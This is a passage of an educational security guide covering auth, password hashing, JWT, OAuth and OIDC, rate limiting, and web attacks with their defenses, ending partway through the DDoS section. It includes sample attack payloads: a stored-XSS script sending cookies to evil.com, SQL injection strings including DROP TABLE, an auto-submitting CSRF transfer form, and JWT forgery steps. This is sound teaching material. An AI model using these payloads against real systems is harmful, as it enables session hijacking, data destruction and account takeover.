# Security in Distributed Systems

> "Security is not a product, but a process." - Bruce Schneier

---

## Table of Contents

1. Authentication vs Authorization
2. Password Storage
3. Session-Based Authentication
4. JWT (JSON Web Tokens)
5. JWT Pitfalls
6. OAuth 2.0
7. OpenID Connect (OIDC)
8. API Security
9. Rate Limiting for Security
10. SQL Injection
11. XSS (Cross-Site Scripting)
12. CSRF (Cross-Site Request Forgery)
13. DDoS Attacks
14. Secret Management
15. mTLS (Mutual TLS)
16. HTTPS Everywhere
17. Security in Microservices - Zero Trust
18. OWASP Top 10
19. Agent Discussion
20. Top 10 Interview Questions

---

## The Mental Model: Think Like an Attacker

Before diving into mechanisms, adopt the right mindset. Security is not about installing a firewall and calling it done. It is a continuous adversarial process where you must anticipate what a motivated, intelligent attacker will do.

**The Castle Analogy is Dead**

Old security thinking: build tall walls (firewall), guard the gate (DMZ), and everything inside is safe. This model fails because:
- Attackers get inside via phishing, supply chain attacks, insider threats
- Once inside, lateral movement is trivial if there is no internal segmentation
- Modern apps run across clouds, CDNs, third-party services - there is no "inside"

**The Zero Trust Analogy: TSA Airport Security**

Modern security: assume every corridor is hostile. Every person (service, user) must prove identity at every checkpoint. No implicit trust based on location.

```
OLD MODEL (Castle):
+--------------------------------------------+
|  FIREWALL WALL                             |
|  +----------------------------------------+|
|  |  Everything inside = TRUSTED           ||
|  |  DB, APIs, services...                 ||
|  +----------------------------------------+|
+--------------------------------------------+
Attacker breaches wall -> game over

NEW MODEL (Zero Trust):
+--------------------------------------------+
|  User -> [AuthN] -> [AuthZ] -> [Service A] |
|                      |                     |
|              [AuthN] -> [AuthZ] -> [DB]    |
|                      |                     |
|              [AuthN] -> [AuthZ] -> [Svc B] |
+--------------------------------------------+
Every hop requires identity + permission proof
```

**The CIA Triad**

All security goals map to three properties:
- **Confidentiality**: Only authorized parties see the data
- **Integrity**: Data is not tampered with in transit or at rest
- **Availability**: The system remains accessible (DDoS prevention)

---

## Authentication vs Authorization

This distinction trips up engineers constantly.

### Authentication (AuthN) - "Who are you?"

Authentication is the process of verifying identity. You prove you are who you claim to be.

**Methods:**
- Something you **know**: password, PIN, security question
- Something you **have**: TOTP app, hardware key (YubiKey), SMS code
- Something you **are**: fingerprint, face scan (biometrics)
- Somewhere you **are**: IP address, geolocation (weak factor)

**Multi-Factor Authentication (MFA)**: combining two or more factors from different categories.

### Authorization (AuthZ) - "What can you do?"

Authorization happens *after* authentication. Given a verified identity, what resources and actions are permitted?

**Models:**
- **RBAC (Role-Based Access Control)**: Alice has role `admin`, which permits `DELETE /users/*`
- **ABAC (Attribute-Based Access Control)**: Allow if `user.department == resource.department AND time.hour BETWEEN 9 AND 17`
- **ACL (Access Control Lists)**: Per-resource lists of who can do what
- **ReBAC (Relationship-Based AC)**: Google Zanzibar model - "user:alice is editor of document:X"

```
Authentication Flow:
+--------+    credentials    +--------------+   token   +---------+
|  User  | ----------------> |  Auth Server | --------> |  App    |
+--------+                   +--------------+           +---------+

Authorization Flow (after AuthN):
+---------+   "can Alice DELETE /users/42?"   +----------------+
|  App    | ---------------------------------> |  Policy Engine |
+---------+                                   +-------+--------+
                                                      |
                                       checks RBAC/ABAC/ACL policies
                                                      |
                                              +--------------+
                                              |  ALLOW/DENY  |
                                              +--------------+
```

### Common Confusion Points

| Scenario | AuthN? | AuthZ? |
|----------|--------|--------|
| Login with password | Yes | No |
| Checking if user can edit a post | No | Yes |
| OAuth2 token validation | Yes (verify token) | No |
| OAuth2 scope checking | No | Yes |
| JWT signature verification | Yes | No |
| JWT claims checking (role: admin) | No | Yes |

**Note**: HTTP 401 means "You are not authenticated." HTTP 403 means "You are authenticated but not authorized."

**Implementation Pseudocode (RBAC)**:

```python
ROLES = {
    "admin":  {"read", "write", "delete", "admin"},
    "editor": {"read", "write"},
    "viewer": {"read"},
}

def authenticate(username, password):
    user = db.get_user(username)
    if user and verify_password(password, user.password_hash):
        return user
    return None  # Authentication FAILED

def authorize(user, action, resource):
    user_permissions = ROLES.get(user.role, set())
    if action not in user_permissions:
        return False  # Authorization DENIED
    if resource.owner_id != user.id and user.role != "admin":
        return False
    return True  # Authorization GRANTED

# Usage:
user = authenticate(req.username, req.password)  # AuthN
if not user:
    return 401  # Unauthorized - not authenticated

if not authorize(user, "delete", post):           # AuthZ
    return 403  # Forbidden - authenticated but not authorized

delete_post(post)
return 200
```

---

## Password Storage

**Never, ever store plaintext passwords.** But hashing alone is not enough.

### Why MD5 and SHA256 Are Wrong for Passwords

MD5 and SHA256 are *fast* cryptographic hash functions. Fast is catastrophic for password hashing:

- A modern GPU can compute **8 billion MD5 hashes per second**
- An attacker with a leaked database can run offline brute-force attacks
- Rainbow tables pre-compute hashes for millions of common passwords
- MD5 is also cryptographically broken (collision attacks exist)

**The right property for password hashing: SLOW and MEMORY-HARD**

### bcrypt

Designed by Niels Provos and David Mazieres in 1999. Still widely used.

```
bcrypt hash format:
$2b$12$SaltSaltSaltSaltSaltSaHashHashHashHashHashHashHashHashHash
 |   |  |------------------| |----------------------------------|
 |   |  22-char salt         31-char hash
 |   cost factor (2^12 = 4096 iterations)
 algorithm version
```

```python
import bcrypt

# Storing a password
def store_password(plaintext):
    salt = bcrypt.gensalt(rounds=12)  # cost=12 means ~250ms on modern HW
    hashed = bcrypt.hashpw(plaintext.encode(), salt)
    return hashed.decode()

# Verifying a password
def verify_password(plaintext, stored_hash):
    return bcrypt.checkpw(plaintext.encode(), stored_hash.encode())
    # Constant-time comparison built in - prevents timing attacks

# WRONG: never do this - timing attack vulnerability!
# if hash(password) == stored_hash: ...
```

**bcrypt limitation**: Maximum password length of 72 bytes (silently truncates beyond that).

### scrypt

Designed by Colin Percival (2009). Memory-hard: requires large amounts of RAM.

```python
import hashlib, os

def hash_password_scrypt(password):
    salt = os.urandom(32)
    # N=2^14=16384 (CPU cost), r=8 (memory), p=1 (parallelism)
    # Memory usage ~= 128 * N * r bytes = 16MB
    key = hashlib.scrypt(
        password.encode(),
        salt=salt,
        n=2**14,
        r=8,
        p=1,
        dklen=32
    )
    return key, salt
```

### Argon2 - The Current Gold Standard

Winner of the Password Hashing Competition (2015). Three variants:
- **Argon2d**: Resistant to GPU cracking
- **Argon2i**: Resistant to side-channel attacks
- **Argon2id**: Hybrid - recommended for password hashing

```python
from argon2 import PasswordHasher
from argon2.exceptions import VerifyMismatchError

ph = PasswordHasher(
    time_cost=3,        # iterations
    memory_cost=65536,  # 64 MB
    parallelism=4,      # CPU threads
    hash_len=32,
    salt_len=16
)

# Hashing
stored_hash = ph.hash("super_secret_password")
# Output: $argon2id$v=19$m=65536,t=3,p=4$<salt>$<hash>

# Verification
try:
    ph.verify(stored_hash, "super_secret_password")
    # Check if rehash needed (if parameters changed)
    if ph.check_needs_rehash(stored_hash):
        new_hash = ph.hash("super_secret_password")
        db.update_hash(user_id, new_hash)
except VerifyMismatchError:
    raise AuthenticationError("Invalid password")
```

### Comparison Table

| Algorithm | Speed | Memory-Hard | GPU-Resistant | Recommended? |
|-----------|-------|-------------|---------------|--------------|
| MD5 | Extremely fast | No | No | NEVER |
| SHA256 | Very fast | No | No | NEVER |
| bcrypt | Slow | No | Moderate | OK (legacy) |
| scrypt | Slow | Yes | Good | Good |
| Argon2id | Slow | Yes | Excellent | BEST |

### Pepper Defense

A secret value stored outside the DB (in config/HSM) added before hashing:

```python
import hmac, os

PEPPER = os.environ["PASSWORD_PEPPER"]  # never in DB

def hash_with_pepper(password, salt):
    peppered = hmac.new(PEPPER.encode(), password.encode(), 'sha256').digest()
    return argon2id_hash(peppered, salt)
```

Even if the entire DB is leaked, the attacker cannot crack passwords without the pepper value.

---

## Session-Based Authentication

The classic web approach: the server remembers who you are.

### How Sessions Work

```
Session-Based Auth Flow:

1. Login Request
   Browser --[POST /login {user, pass}]--> Server
   
2. Server validates, creates session
   sessions["abc123"] = {user_id: 42, expires: +2hr}
   Server --[Set-Cookie: session_id=abc123; HttpOnly; Secure]--> Browser
   
3. Subsequent Requests  
   Browser --[GET /dashboard, Cookie: session_id=abc123]--> Server
   Server: lookup sessions["abc123"] -> user_id=42 -> AUTHORIZED
   
4. Logout
   Server: DELETE sessions["abc123"]
   Server --[Set-Cookie: session_id=; expires=past]--> Browser
```

### Server-Side Session Storage

Sessions must be stored in a shared store accessible to all app servers:

```
Without Shared Session Store (BROKEN with multiple servers):
  Request 1 -> Server A -> Found session -> OK
  Request 2 -> Server B -> Session NOT FOUND -> 401 !!

With Redis Session Store:
  Request 1 -> Server A -> Redis["abc123"] -> user_id=42 -> OK
  Request 2 -> Server B -> Redis["abc123"] -> user_id=42 -> OK

Architecture:
+----------+     +----------+     +----------+
| Server A |     | Server B |     | Server C |
+----+-----+     +----+-----+     +----+-----+
     |                |                |
     +----------------+----------------+
                      |
                 +----+----+
                 |  Redis  |  (shared session store)
                 +---------+
```

### Cookie Security Flags

```
Set-Cookie: session_id=abc123; 
            HttpOnly;           <- JS cannot read this cookie
            Secure;             <- Only sent over HTTPS
            SameSite=Strict;    <- Not sent on cross-site requests
            Path=/;
            Max-Age=7200        <- Expires in 2 hours
```

| Flag | Purpose | Attack Prevented |
|------|---------|-----------------|
| HttpOnly | Inaccessible to JavaScript | XSS session theft |
| Secure | HTTPS only | Network eavesdropping |
| SameSite=Strict | Not sent cross-origin | CSRF |
| SameSite=Lax | Sent on top-level navigation only | Partial CSRF |
| Short Max-Age | Session expires | Session hijacking longevity |

### Session Fixation Attack

```
Attack Flow:
1. Attacker visits site -> gets session_id=ATTACKER_KNOWN_ID
2. Attacker tricks victim: click link with ?session=ATTACKER_KNOWN_ID
3. Victim logs in - if server does NOT regenerate session ID:
   victim is now authenticated with ATTACKER_KNOWN_ID
4. Attacker uses ATTACKER_KNOWN_ID -> victim's session!

Defense: Always regenerate session ID after successful login!

WRONG:  session["user_id"] = logged_in_user.id  (same session ID kept)

CORRECT:
  session.invalidate()          # delete old session
  new_session = session.regenerate()  # new random session ID
  new_session["user_id"] = logged_in_user.id
```

---

## JWT (JSON Web Tokens)

JWT enables **stateless** authentication - the server does not need to store session data.

### Anatomy of a JWT

```
JWT = Base64URL(Header) + "." + Base64URL(Payload) + "." + Signature

Header (decoded):
{
  "alg": "HS256",   <- signing algorithm
  "typ": "JWT"
}

Payload (decoded):
{
  "sub": "42",              <- subject (user ID)
  "name": "Alice",
  "role": "admin",
  "iat": 1699000000,        <- issued at (Unix timestamp)
  "exp": 1700000000,        <- expiry (Unix timestamp)
  "jti": "unique-token-id"  <- JWT ID (for revocation)
}

Signature:
HMACSHA256(
  base64url(header) + "." + base64url(payload),
  SECRET_KEY
)
```

### JWT Verification Flow

```
Client                              Server
  |                                    |
  |---- GET /api/data ---------------->|
  |     Authorization: Bearer <JWT>    |
  |                                    |
  |                      1. Split JWT into 3 parts
  |                      2. Decode header -> get "alg"
  |                      3. Recompute signature using secret key
  |                      4. Compare computed sig vs token sig
  |                      5. Check exp claim (not expired?)
  |                      6. Check iss, aud claims if needed
  |                                    |
  |<--- 200 OK (data) -----------------|  (if valid)
  |<--- 401 Unauthorized --------------|  (if invalid/expired)
```

### Refresh Token Pattern

Access tokens are short-lived (15 min). Refresh tokens are long-lived (7-30 days).

```
Token Lifecycle:

  Login -> [Access Token: 15min] + [Refresh Token: 30d]

  Normal request:
  Client --[Access Token]--> Resource Server --> 200 OK

  Token expired (401):
  Client --[Refresh Token]--> Auth Server
        <--[New Access Token + New Refresh Token]--
  Client --[New Access Token]--> Resource Server --> 200 OK

  Refresh token expired/revoked:
  Client --[Refresh Token]--> Auth Server --> 401
  Client must re-authenticate with credentials
```

**Refresh token rotation implementation**:

```python
def refresh_access_token(refresh_token):
    payload = verify_refresh_token(refresh_token)
    if not payload:
        raise InvalidTokenError()
    
    # Rotation check: if this token was already used, theft detected
    if db.is_refresh_token_used(refresh_token):
        # Revoke ALL tokens for this user
        db.revoke_all_user_tokens(payload["sub"])
        raise TokenTheftDetectedError()
    
    db.mark_refresh_token_used(refresh_token)
    
    new_access = generate_access_token(payload["sub"])
    new_refresh = generate_refresh_token(payload["sub"])
    db.store_refresh_token(new_refresh)
    
    return {"access_token": new_access, "refresh_token": new_refresh}
```

### JWT vs Sessions Comparison

| Aspect | Sessions | JWT |
|--------|----------|-----|
| State | Server-side | Stateless (client-side) |
| Revocation | Instant (delete session) | Difficult (wait for expiry) |
| Scalability | Requires shared store (Redis) | Any server can verify |
| Token size | Small cookie (ID only) | Larger (encoded claims) |
| DB lookup per request | Required | Not required |
| Best for | Traditional web apps | APIs, microservices, mobile |

---

## JWT Pitfalls

### 1. The "none" Algorithm Attack (Critical)

```
Attack:
1. Attacker has valid JWT:
   Header: {"alg": "HS256"}, Payload: {"role": "user"}, valid_sig

2. Attacker modifies:
   Header: {"alg": "none"}, Payload: {"role": "admin"}, empty_sig

3. Vulnerable server trusts the "alg" field from the token:
   if header["alg"] == "none": return True  # NO SIGNATURE CHECK!
   
4. Attacker is now admin. Entire system compromised.

Defense - ALWAYS specify allowed algorithms explicitly:
   jwt.decode(token, secret, algorithms=["HS256"])
   # NEVER: algorithms=header["alg"]
```

### 2. RS256 Confusion Attack

```
If server uses RS256 (asymmetric) and attacker knows the PUBLIC key:
1. Attacker crafts JWT with alg=HS256
2. Signs it using the server PUBLIC KEY (which is... public)
3. Vulnerable server: "alg is HS256, verify with my HS256 key"
   (which IS the public key in this confused implementation)
4. Verification passes! Attacker forges any payload.

Defense: Strictly enforce which algorithm each key is used with.
```

### 3. JWT Storage: localStorage vs httpOnly Cookie

```
localStorage:
  - Accessible by ANY JavaScript on the page
  - XSS attack -> JS reads localStorage -> steals JWT
  - Attacker exfiltrates token, uses it from anywhere

httpOnly Cookie:
  - JavaScript CANNOT read this cookie at all
  - XSS can make requests using the cookie (auto-sent by browser)
  - But cannot steal and exfiltrate the token
  - Requires CSRF protection as trade-off

Best practice: httpOnly + Secure + SameSite=Strict cookie
  Add CSRF tokens for state-changing requests
```

### 4. JWT Revocation Problem

JWTs are stateless - you cannot "delete" one from the server. Solutions:

```
Strategy 1: Short expiry (15 min) + Refresh tokens
  Risk window: 15 minutes max if token stolen

Strategy 2: Blocklist (denylist) in Redis
  Store revoked jti claims with TTL = token expiry
  One Redis read per request (~0.5ms overhead)

Strategy 3: Token version in user record
  Store token_version in DB
  JWT contains this version; increment on logout
  One DB read per request

Strategy 4 (most common in production):
  Short-lived access tokens (15 min, stateless) +
  Revocable refresh tokens (in DB)
  Logout: revoke refresh token immediately
  Access tokens: expire naturally in 15 min window
```

---

## OAuth 2.0

OAuth 2.0 is an **authorization framework** (NOT authentication). It lets a third-party app access resources on behalf of a user, without sharing the user's password.

**Real-world analogy**: You give Airbnb access to your Google Calendar to check availability. You log into Google directly - Airbnb never sees your Google password.

### OAuth 2.0 Roles

| Role | Description | Example |
|------|-------------|---------|
| Resource Owner | The user | You |
| Client | Third-party app | Airbnb |
| Authorization Server | Issues tokens | Google Auth |
| Resource Server | Holds protected data | Google Calendar API |

### Authorization Code Flow (Most Secure)

```
User        Client App         Auth Server        Resource Server
 |                |                  |                    |
 |--click Login-->|                  |                    |
 |                |--redirect------->|                    |
 |                |  /authorize?     |                    |
 |                |  client_id=X     |                    |
 |                |  redirect_uri=Y  |                    |
 |                |  scope=calendar  |                    |
 |                |  state=RANDOM    |                    |
 |<--Google login page shown---------|                    |
 |--enter credentials--------------->|                    |
 |                |<--redirect back--|                    |
 |                |  ?code=AUTH_CODE |                    |
 |                |  &state=RANDOM   |                    |
 |                |                  |                    |
 |                |--POST /token---->|                    |
 |                |  code=AUTH_CODE  |                    |
 |                |  client_secret   |                    |
 |                |<--access_token---|                    |
 |                |   refresh_token  |                    |
 |                |                  |                    |
 |                |--GET /calendar with Bearer token----->|
 |                |<--calendar data------------------------
```

The `state` parameter prevents CSRF on the OAuth redirect.
The `code` is short-lived (10 min) and single-use.
Token exchange is server-to-server (client_secret never exposed to browser).

### PKCE (Proof Key for Code Exchange) - For SPAs and Mobile

Mobile apps cannot securely store a `client_secret`. PKCE uses a per-request cryptographic challenge:

```
1. Client generates:
   code_verifier = cryptographically_random_string(43-128 chars)
   code_challenge = BASE64URL(SHA256(code_verifier))

2. Authorization request includes:
   code_challenge=<hash>
   code_challenge_method=S256

3. Token request includes:
   code_verifier=<original plaintext>

4. Auth server verifies:
   SHA256(code_verifier) == stored_code_challenge
   If match -> grant tokens

Why this helps:
  Attacker intercepts AUTH_CODE -> tries to exchange for token
  Attacker does NOT have code_verifier (never transmitted)
  Auth server rejects the exchange -> code is useless
```

### Client Credentials (Machine-to-Machine)

```
When Service A needs to call Service B - no user involved:

Service A --[POST /token, client_id, client_secret]--> Auth Server
          <--[access_token]--
Service A --[GET /data, Bearer access_token]----------> Service B
```

### Implicit Flow (DEPRECATED)

Formerly used for SPAs. Access token returned directly in redirect URL. Insecure. Fully replaced by Authorization Code + PKCE.

### OAuth 2.0 Scopes

```
scope=email profile     -> can read email and profile only
scope=calendar.read     -> can READ calendar, cannot write
scope=calendar          -> full calendar access
scope=admin             -> full admin access

Principle of Least Privilege: Request only the scopes you actually need.
```

---

## OpenID Connect (OIDC)

OAuth 2.0 is for authorization. OIDC adds **authentication** on top of OAuth 2.0.

```
OAuth 2.0 answers: "Can this app access my Google Calendar?"
OIDC answers:      "Who is this user? (verified by Google)"

OIDC adds:
  1. ID Token (always a JWT, contains user identity claims)
  2. UserInfo endpoint (for additional user claims)
  3. Standard claims: sub, email, name, picture, etc.
  4. Discovery document at /.well-known/openid-configuration
```

### ID Token vs Access Token

```
Access Token:
  - May be opaque string or JWT
  - Used to access Resource Server APIs
  - Contains: scopes, expiry

ID Token (OIDC):
  - Always a JWT
  - Used by Client app to know who the user is
  - Contains: sub (user ID), iss (issuer), aud (audience), email, name
  - NEVER send ID token to a Resource Server API

Auth Server issues all three:
  +-- access_token (for calling APIs)
  +-- id_token (your identity: who you are)
  +-- refresh_token (get new tokens when access_token expires)
```

### OIDC Discovery Document

```
GET https://accounts.google.com/.well-known/openid-configuration

Returns JSON:
{
  "issuer": "https://accounts.google.com",
  "authorization_endpoint": "https://accounts.google.com/o/oauth2/v2/auth",
  "token_endpoint": "https://oauth2.googleapis.com/token",
  "jwks_uri": "https://www.googleapis.com/oauth2/v3/certs",
  "userinfo_endpoint": "https://openidconnect.googleapis.com/v1/userinfo",
  "scopes_supported": ["openid", "email", "profile"]
}

Clients auto-configure from this document.
jwks_uri provides public keys to verify ID token signatures.
```

---

## API Security

### API Keys vs JWT vs mTLS

| | API Key | JWT | mTLS |
|--|---------|-----|------|
| Auth type | Static string | Signed token | Client certificate |
| Expiry | No (manual revoke) | Yes (built-in exp) | Certificate expiry |
| User context | No | Yes (claims) | Via cert Subject |
| Revocation | Simple (delete) | Hard (wait for exp) | CRL/OCSP |
| Complexity | Low | Medium | High |
| Best for | B2B/dev APIs | User APIs | Service-to-service |

### API Key Best Practices

```python
import secrets, hashlib

def generate_api_key():
    # Generate with cryptographically secure randomness (256 bits)
    key = "sk_live_" + secrets.token_urlsafe(32)
    # Hash for storage - SHA-256 is fine for long random tokens
    key_hash = hashlib.sha256(key.encode()).hexdigest()
    return key, key_hash  # show key once to user, store hash

def verify_api_key(provided_key):
    key_hash = hashlib.sha256(provided_key.encode()).hexdigest()
    api_key = db.get_api_key_by_hash(key_hash)  # index on hash column!
    if not api_key or not api_key.is_active:
        return None
    if api_key.expires_at and api_key.expires_at < now():
        return None
    db.update_last_used_async(api_key.id)  # do not block the request
    return api_key

# Rate limit per API key
def check_rate_limit(api_key_id, limit=1000, window_sec=3600):
    key = f"ratelimit:{api_key_id}"
    count = redis.incr(key)
    if count == 1:
        redis.expire(key, window_sec)
    return count <= limit
```

---

## Rate Limiting for Security

Rate limiting prevents brute force attacks, credential stuffing, and API abuse.

### Token Bucket Algorithm

```
Token Bucket:
  Bucket capacity: 100 tokens
  Refill rate: 10 tokens/second
  
  Request arrives -> consume 1 token
  Bucket empty -> reject with 429 Too Many Requests
  Allows burst up to capacity, then limits to refill rate

def check_rate_limit_token_bucket(user_id, capacity=100, refill_rate=10):
    now = time.time()
    key = f"bucket:{user_id}"
    
    data = redis.hmget(key, ["tokens", "last_refill"])
    tokens = float(data[0] or capacity)
    last_refill = float(data[1] or now)
    
    # Refill tokens based on elapsed time
    elapsed = now - last_refill
    tokens = min(capacity, tokens + elapsed * refill_rate)
    
    if tokens < 1:
        return False  # Rate limited -> return 429
    
    tokens -= 1
    redis.hmset(key, {"tokens": tokens, "last_refill": now})
    redis.expire(key, 3600)
    return True
```

### Sliding Window Counter

```python
def sliding_window(user_id, limit=100, window_sec=60):
    now = time.time()
    key = f"requests:{user_id}"
    pipe = redis.pipeline()
    pipe.zremrangebyscore(key, 0, now - window_sec)  # remove old entries
    pipe.zcard(key)                                    # count current
    pipe.zadd(key, {str(now): now})                   # add this request
    pipe.expire(key, window_sec)
    results = pipe.execute()
    count = results[1]
    return count < limit
```

### Security-Specific Rate Limiting Rules

```
Login endpoint (brute force prevention):
  5 attempts per username per 15 minutes -> account lockout
  20 attempts per IP per hour -> IP block
  Exponential backoff: 1s, 2s, 4s, 8s delay between attempts
  CAPTCHA after 3 consecutive failures

Password reset endpoint:
  3 requests per user per hour
  5 requests per IP per hour

API endpoints:
  1000 req/hour per API key (adjust per tier)
  10 req/second burst limit

Account registration:
  5 new accounts per IP per day (prevent mass account creation)
```

---

## SQL Injection

The top web vulnerability for two decades. Still extremely common.

### What Is SQL Injection?

User input is interpreted as SQL code rather than data.

```sql
-- Vulnerable code (Python string concatenation):
query = "SELECT * FROM users WHERE username = '" + username + "'"

-- Attack 1: Login bypass
-- username = "admin'--"
SELECT * FROM users WHERE username = 'admin'--' AND password = 'x'
-- The -- comments out the password check -> returns admin user

-- Attack 2: Data exfiltration
-- username = "' UNION SELECT password,null FROM users--"
SELECT * FROM users WHERE username = '' UNION SELECT password,null FROM users--'

-- Attack 3: DROP TABLE
-- username = "'; DROP TABLE users; --"
SELECT * FROM users WHERE username = ''; DROP TABLE users; --'
```

### Parameterized Queries (The Fix)

```python
# WRONG - vulnerable to SQL injection
def get_user_wrong(username):
    query = f"SELECT * FROM users WHERE username = '{username}'"
    return db.execute(query)

# CORRECT - parameterized query (? is a placeholder)
def get_user_correct(username):
    query = "SELECT * FROM users WHERE username = ?"
    return db.execute(query, (username,))
    # DB driver escapes the value before inserting into query

# Django ORM - safe by default
user = User.objects.get(username=username)

# Django raw SQL - still safe with params
with connection.cursor() as cursor:
    cursor.execute("SELECT * FROM users WHERE username = %s", [username])

# SQLAlchemy - safe with text() + params
result = db.execute(
    text("SELECT * FROM users WHERE username = :name"),
    {"name": username}
)
```

### Defense in Depth Against SQL Injection

```
Layer 1: Parameterized queries / prepared statements (PRIMARY DEFENSE)
Layer 2: ORM with zero raw string concatenation
Layer 3: Input validation (allowlist expected character sets)
Layer 4: Least-privilege DB user
         App user: SELECT, INSERT, UPDATE on specific tables only
         No: DROP, CREATE, ALTER, TRUNCATE, EXEC stored procs
Layer 5: WAF (Web Application Firewall) - detects common patterns
Layer 6: Error handling - never expose raw SQL errors to end users
```

### Second-Order SQL Injection

```
Data stored safely can be injected later in unexpected code paths.

Step 1: User registers with username: admin'--
        Stored safely via parameterized query -> OK
        
Step 2: Admin batch script (poorly written):
        query = "UPDATE users SET status='active' WHERE username='"
                + db.get_username(user_id) + "'"
        The stored username is now concatenated!
        admin'-- -> UPDATE users SET status='active' WHERE username='admin'--'
        -> Affects admin account!

Defense: Use parameterized queries EVERYWHERE, not just at input points.
         All code paths that read from DB and use data in subsequent
         queries must be parameterized.
```

---

## XSS (Cross-Site Scripting)

XSS attacks inject malicious scripts into web pages viewed by other users.

### Types of XSS

#### 1. Stored (Persistent) XSS - Highest Impact

```
Attack:
1. Attacker posts a comment:
   <script>
   document.location='https://evil.com/steal?c='+document.cookie
   </script>

2. Comment is stored in the database

3. Every user who views the page:
   - Receives the HTML containing the malicious script
   - Browser executes the script
   - Their cookies are sent to evil.com
   - Attacker hijacks all affected sessions

Impact: ALL users are affected. Persists until the post is deleted.
```

#### 2. Reflected XSS

```
Attack:
1. Attacker crafts a URL:
   https://bank.com/search?q=<script>steal_cookies()</script>

2. Server reflects the query parameter in the response HTML:
   <h1>Search results for: <script>steal_cookies()</script></h1>

3. Victim clicks the malicious link (from phishing email)
4. Browser executes the injected script

Impact: Only affects users who click the specific malicious link.
```

#### 3. DOM-Based XSS (Hardest to Detect)

```
Attack (server never sees the payload):
// Vulnerable code in a legitimate page:
document.getElementById("output").innerHTML = window.location.hash.substring(1);

// Attacker URL:
https://victim.com/page#<img src=x onerror="steal_cookies()">

// Browser parses hash, sets innerHTML -> onerror fires
// HTTP request logs show nothing unusual - payload never hits server!
// Server-side scanners are blind to this.

Defense: Use textContent instead of innerHTML:
document.getElementById("output").textContent = window.location.hash.substring(1);
```

### XSS Defense Mechanisms

```
1. Output Encoding (primary defense):
   HTML context:  & -> &amp;  < -> &lt;  > -> &gt;  " -> &quot;
   
   Modern frameworks auto-escape:
   React: {userInput} is safe (auto-escaped as text)
          dangerouslySetInnerHTML={{__html: userInput}} is UNSAFE
   
   Vue:   {{ userInput }} is safe
          v-html="userInput" is UNSAFE

2. Content Security Policy (CSP):
   Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-RANDOM'
   
   Nonce approach: server generates unique nonce per response
   Only script tags with matching nonce execute
   Injected <script> tags have no nonce -> browser blocks them
   
3. HttpOnly Cookies:
   Even if XSS executes, cookies cannot be read by JS
   Limits what attacker can steal (no session token exfiltration)

4. Input Sanitization (for when you MUST accept HTML input):
   DOMPurify.sanitize(userHtmlInput)
   Strips dangerous tags/attributes, keeps safe formatting
```

---

## CSRF (Cross-Site Request Forgery)

CSRF tricks authenticated users into performing unintended actions.

### How CSRF Works

```
Scenario: You are logged into bank.com (session cookie in browser)

Attacker's evil.com page:
<form action="https://bank.com/transfer" method="POST" id="f">
  <input type="hidden" name="to" value="attacker_account">
  <input type="hidden" name="amount" value="10000">
</form>
<script>document.getElementById('f').submit();</script>

When you visit evil.com:
1. JavaScript auto-submits the form
2. Browser sends POST to bank.com
3. Browser automatically includes bank.com session cookie!
4. Bank server sees valid session -> processes the $10,000 transfer
5. Attacker wins without ever seeing your credentials
```

### CSRF Token Defense

```
CSRF Token Flow:

1. Server generates random token per session:
   session["csrf_token"] = secrets.token_hex(32)

2. Token embedded in every state-changing form:
   <form action="/transfer" method="POST">
     <input type="hidden" name="csrf_token" value="abc123xyz">
   </form>

3. Server validates on every POST/PUT/DELETE:
   def handle_transfer(request):
       provided = request.form["csrf_token"]
       expected = session["csrf_token"]
       if not hmac.compare_digest(provided, expected):
           return 403  # CSRF attack detected and blocked!
       # proceed with transfer...

4. Why attacker cannot forge this:
   - Attacker's form on evil.com cannot read bank.com's session
   - Same-Origin Policy prevents cross-origin JS from reading cookies
   - Attacker cannot know the correct csrf_token value
```

### SameSite Cookie as CSRF Defense

```
SameSite=Strict:
  Cookie NEVER sent on cross-site requests (forms, fetch, etc.)
  Fully prevents CSRF
  May break legitimate cross-site navigations (OAuth redirects)

SameSite=Lax:
  Cookie sent on top-level navigation GET requests only
  Prevents POST/PUT/DELETE CSRF
  Default in modern browsers (Chrome 80+)

SameSite=None:
  Cookie sent on all requests (legacy behavior)
  Requires Secure flag
  CSRF risk without additional protections

Recommendation:
  session cookies: SameSite=Strict (or Lax minimum)
  Add CSRF tokens for state-changing requests (defense in depth)
  Check Origin/Referer headers as additional layer
```

---

## DDoS Attacks

Distributed Denial of Service attacks overwhelm systems with traffic to make them unavailable.

### Attack Layers

```
OSI Model - Different attack types target different layers:

Layer 7 (Application): HTTP Floods, Slowloris, CC attacks
  Hard to distinguish from legitimate traffic
  Target: server CPU, application logic, DB connections

Layer 4 (Transport): SYN Floods, UDP Floods, ACK Floods
  Target: network connections, kernel resources

Layer 3 (Network): ICMP Floods, IP Fragmentation
  Target: raw bandwidth
  Can reach Tbps with amplification attacks
```

### Volumetric Attacks and Amplification

```
Amplification attack (reflection DDoS):
  Attacker sends small packet to open DNS/NTP server
  Spoofs source IP as VICTIM's IP
  Server sends LARGE response to victim
  
  Amplification factors:
  DNS:       50x amplification
  NTP:      500x amplification
  Memcached: 51,000x amplification!
  
  Math: 1000 servers x 1KB request = 1MB/s attacker bandwidth
        With Memcached (51,000x): 1MB/s -> 51GB/s DDoS!
```

### SYN Flood and SYN Cookies

```
Normal TCP Handshake:
  Client -> SYN -> Server (Server allocates memory, starts timer)
  Client <- SYN-ACK <- Server
  Client -> ACK -> Server (Connection established)

SYN Flood Attack:
  Attacker -> millions of SYN (spoofed source IPs) -> Server
  Server allocates memory for each half-open connection
  Waits for ACK that never arrives
  Connection table fills -> legitimate users cannot connect

SYN Cookie Defense (Linux kernel default):
  Server encodes connection state into the TCP sequence number
  Does NOT allocate memory until valid ACK is received
  Legitimate client's ACK contains the correct encoded value
  Forged SYNs never produce valid ACKs -> no memory wasted
```

### Slowloris Attack

```
Slowloris - attacks web servers with limited connections:
  Normal HTTP request: send complete headers, receive response
  
  Slowloris:
  1. Open many connections to server
  2. Send HTTP headers very slowly (1 byte every 10 seconds)
  3. Never complete the request -> hold connection open indefinitely
  4. Server's connection pool fills -> legitimate users get "connection refused"
  
  Defense:
  - Short read timeout on HTTP headers (30 seconds max)
  - Limit connections per IP
  - Reverse proxy (nginx) handles slow connections, buffers, forwards complete requests
```

### How Cloudflare Handles DDoS at Scale

```
Cloudflare Network Architecture:

Internet Traffic
     |
     v
  Anycast BGP Routing (same IP announced from 200+ PoPs globally)
     |
     +-> New York PoP (absorbs nearby attack traffic locally)
     |
     +-> London PoP (absorbs nearby attack traffic locally)
     |
     +-> Singapore PoP (absorbs nearby attack traffic locally)
     |
     v
